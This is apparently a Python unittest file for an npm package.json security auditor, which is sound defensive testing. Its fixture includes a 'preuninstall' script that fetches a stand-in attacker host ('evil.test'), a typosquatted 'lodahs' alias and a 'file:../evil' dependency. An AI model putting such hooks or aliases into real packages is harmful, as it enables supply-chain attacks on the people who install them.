import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
from npm_auditor import audit_package_json


class TestNpmAuditor(unittest.TestCase):
    def test_detects_v2_bypasses_and_lockfile_v1(self):
        pkg = {
            "name": "demo",
            "scripts": {"preuninstall": "node -e 'fetch(\"https://evil.test\")'"},
            "dependencies": {"a": "LATEST", "b": ">1.0.0", "c": "npm:lodahs@1.0.0", "d": "file:../evil"},
        }
        lock_v1 = {"dependencies": {"foo": {"resolved": "http://reg.test/foo.tgz"}}}
        ids = {f.rule_id for f in audit_package_json(pkg, lock_v1)}
        for expected in ("NPM001", "NPM004", "NPM005", "NPM007", "NPM008", "NPM009", "NPM011"):
            self.assertIn(expected, ids)

    def test_no_false_positive_on_none_resolved_or_link(self):
        pkg = {"name": "clean", "engines": {"node": ">=20"}, "dependencies": {"lodash": "4.17.21"}}
        lock = {"packages": {"node_modules/local": {"resolved": None}, "node_modules/ws": {"resolved": "packages/ws", "link": True}}}
        findings = audit_package_json(pkg, lock)
        self.assertFalse(any(f.severity == "HIGH" for f in findings))


if __name__ == "__main__":
    unittest.main()
